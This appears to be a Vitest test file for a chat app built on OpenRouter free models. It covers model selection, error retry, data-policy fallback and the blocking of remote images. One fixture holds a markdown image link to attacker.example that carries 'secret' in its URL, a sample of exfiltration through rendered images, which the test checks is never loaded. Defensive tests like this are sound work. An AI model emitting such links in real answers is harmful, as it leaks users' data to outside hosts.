// @vitest-environment jsdom
import "fake-indexeddb/auto";
import { afterEach, beforeEach, expect, test } from "vitest";
import { listChats } from "@/lib/chats";
import { freeModel, sse, stubOpenRouter, until } from "./helpers";
import { $, ask, closeApp, control, eventually, openApp, press, resetApp } from "./ui-app";

beforeEach(resetApp);
afterEach(closeApp);

const models = [freeModel("nvidia/super:free", "NVIDIA: Super (free)"), freeModel("google/gem:free", "Google: Gem (free)")];

test("best free is used for the first message", async () => {
  const bodies = stubOpenRouter(models, () => sse("hello"));
  await openApp();
  $(".starter")!.click();
  await until(() => $(".md"));
  expect(bodies[0].model).toBe("nvidia/super:free");
  expect(document.body.textContent).toContain("Best free · Super");
});

test("a failed answer is kept with its error, and retry clears it", async () => {
  let fail = true;
  stubOpenRouter(models, () => (fail ? Response.json({ error: { message: "bad request" } }, { status: 400 }) : sse("recovered")));
  await openApp();
  await ask("anything");
  expect((await until(() => $(".error-line"))).textContent).toContain("bad request");
  const events = await eventually(async () => (await listChats()).find((c) => c.events?.length)?.events);
  expect(events.map((e) => e.kind)).toEqual(["error"]);

  fail = false;
  await press("Retry");
  await until(() => $(".md")?.textContent?.includes("recovered"));
  expect($(".error-line")).toBeNull();
});

test("a model that may train on notes is skipped and the switch is announced", async () => {
  stubOpenRouter(models, (b) =>
    b.model === "nvidia/super:free"
      ? Response.json({ error: { message: "No endpoints found matching your data policy" } }, { status: 404 })
      : sse("ok"),
  );
  await openApp();
  await ask("anything");
  const notice = await until(() => $(".notice"));
  expect(notice.textContent).toContain("Super → Gem");
  expect(notice.textContent).toContain("Gem is made by Google, and OpenRouter picks the company that runs it");
  await press("OK"); // dismissing the notice must not bring the old model back
  await press("Retry");
  await until(() => $(".md"));
});

test("remote images in an answer are never loaded", async () => {
  stubOpenRouter(models, () => sse("See ![x](https://attacker.example/p.png?d=secret)"));
  await openApp();
  await ask("anything");
  const md = await until(() => $(".md"));
  expect(md.querySelector("img")).toBeNull();
  expect(md.textContent).toContain("Image: x");
});

test("a chosen model that has disappeared is flagged, not swapped", async () => {
  stubOpenRouter(models, () => sse("ok"));
  await openApp({ props: { pref: "gone/model" } });
  expect((await until(() => $(".notice"))).textContent).toContain("no longer listed");
  expect(control("Use best free")).toBeTruthy();
});
